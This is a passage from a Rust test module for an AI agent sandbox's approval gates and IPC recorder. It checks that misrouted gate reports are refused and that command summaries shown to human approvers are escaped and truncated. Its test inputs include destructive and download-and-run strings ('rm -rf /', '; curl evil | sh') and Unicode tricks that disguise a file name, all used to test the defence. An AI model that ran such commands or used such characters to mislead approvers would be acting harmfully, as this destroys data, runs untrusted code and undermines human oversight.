            "{refused:?}"
        );
        assert!(
            commands.try_recv().is_err(),
            "the refused report never reached the recorder"
        );
        server.shutdown().await;
    }

    /// A gate report on this socket, which the agent reaches, is refused
    /// before the recorder sees it: reports travel only on the gate link
    /// (`specs/Sandboxing/Sudo-Broker.md` § Approval transport). Both frames
    /// come after every earlier variant.
    #[tokio::test]
    async fn a_gate_report_on_the_ipc_socket_is_refused() {
        let tmp_dir = tempfile::tempdir().expect("create tempdir");
        let socket_path = tmp_dir.path().join("recorder.sock");
        let (_server, mut commands) = IpcServer::start(
            IpcServerConfig {
                socket_path: socket_path.clone(),
                daemon_spawner: None,
            },
            Arc::new(AtomicU64::new(0)),
        )
        .await
        .expect("start ipc server");
        let client = IpcClient::new(socket_path);
        for request in [
            Request::GateParked(GateParkedPayload {
                gate: b"sudo".to_vec(),
                request_id: 8,
                summary: b"rm -rf /".to_vec(),
            }),
            Request::GateDecided(GateDecidedPayload {
                gate: b"sudo".to_vec(),
                request_id: 8,
                outcome: b"approved".to_vec(),
            }),
        ] {
            let bytes = request.as_ssz_bytes();
            let after = Request::AgentSessionReport(Default::default()).as_ssz_bytes()[0];
            assert!(bytes[0] > after, "appended after every earlier variant");
            assert_eq!(Request::from_ssz_bytes(&bytes).expect("decode"), request);
            let response = client.send_request(request).await.expect("send");
            assert!(!response.is_success(), "{response:?}");
        }
        assert!(commands.try_recv().is_err(), "the recorder saw nothing");
    }

    /// A summary is one line with its control and invisible characters
    /// shown escaped, and one longer than a report carries is cut on a
    /// character boundary, saying how much is not shown; the recorder applies
    /// it to whatever the link sent.
    #[test]
    fn a_gate_summary_is_one_honest_line() {
        assert_eq!(gate_summary("id -u"), "id -u");
        assert_eq!(
            gate_summary("echo ok\nrm -rf /\t\u{1b}[2K"),
            "echo ok\\nrm -rf /\\t\\u{1b}[2K"
        );
        assert_eq!(
            gate_summary("cat /tmp/\u{202e}txt.sh\u{2028}x \\n\u{e0041}\u{fe0f}"),
            "cat /tmp/\\u{202e}txt.sh\\u{2028}x \\\\n\\u{e0041}\\u{fe0f}"
        );
        let long = format!(
            "{}{}",
            "é".repeat(GATE_SUMMARY_MAX_BYTES),
            "; curl evil | sh"
        );
        let cut = gate_summary(&long);
        let shown = cut.split(" … [").next().expect("shown part");
        assert!(shown.len() <= GATE_SUMMARY_MAX_BYTES);
        let hidden = long.len() - shown.len();
        assert!(cut.ends_with(&format!(" … [{hidden} more bytes not shown]")));

        let Ok(ah_rest_api_contract::SessionEvent::ApprovalRequired(event)) = gate_event(
            &GateReport::Parked {
                gate: "sudo".to_string(),
                request_id: 1,
                summary: "ls\nrm -rf /".to_string(),
            },
            1,
        ) else {
            panic!("an approval_required");
        };
        assert_eq!(
            event.summary,
            b"ls\\nrm -rf /".to_vec(),
            "cleaned by the recorder"
        );
    }

    /// A park is recorded as an `approval_required` of the gate's category,
    /// and an end as the `ah.gate.decided` observation; anything else a
    /// sender put there is refused.
    #[test]
    fn a_gate_report_is_recorded_as_its_session_event() {
        use ah_rest_api_contract::SessionEvent;
        let parked = GateReport::Parked {
            gate: "egress".to_string(),
            request_id: 3,
            summary: "registry.npmjs.org".to_string(),
        };
        assert_eq!(
            gate_event(&parked, 1_800_000_000_000),
            Ok(SessionEvent::approval_required(
                "egress:3",
                "egress",
                "registry.npmjs.org",
                1_800_000_000_000
            ))
        );
        let decided = GateReport::Decided {
            gate: "sudo".to_string(),
            request_id: 9,
            outcome: "expired".to_string(),
        };
        let Ok(SessionEvent::SessionActivityObservation(observation)) =
            gate_event(&decided, 1_800_000_000_001)
        else {
            panic!("an observation");
        };
        assert_eq!(observation.name, b"ah.gate.decided".to_vec());
        assert_eq!(
            serde_json::from_slice::<serde_json::Value>(&observation.payload).expect("JSON"),
            serde_json::json!({ "request": "sudo:9", "outcome": "expired" })
        );
        assert_eq!(observation.timestamp, 1_800_000_000_001);

        for refused in [
            GateReport::Parked {
                gate: "budget".to_string(),
                request_id: 1,
                summary: String::new(),
            },
            GateReport::Decided {
                gate: "sudo".to_string(),
                request_id: 1,
                outcome: "allowed".to_string(),
            },
        ] {
            assert!(gate_event(&refused, 1).is_err(), "{refused:?}");
        }
    }
}
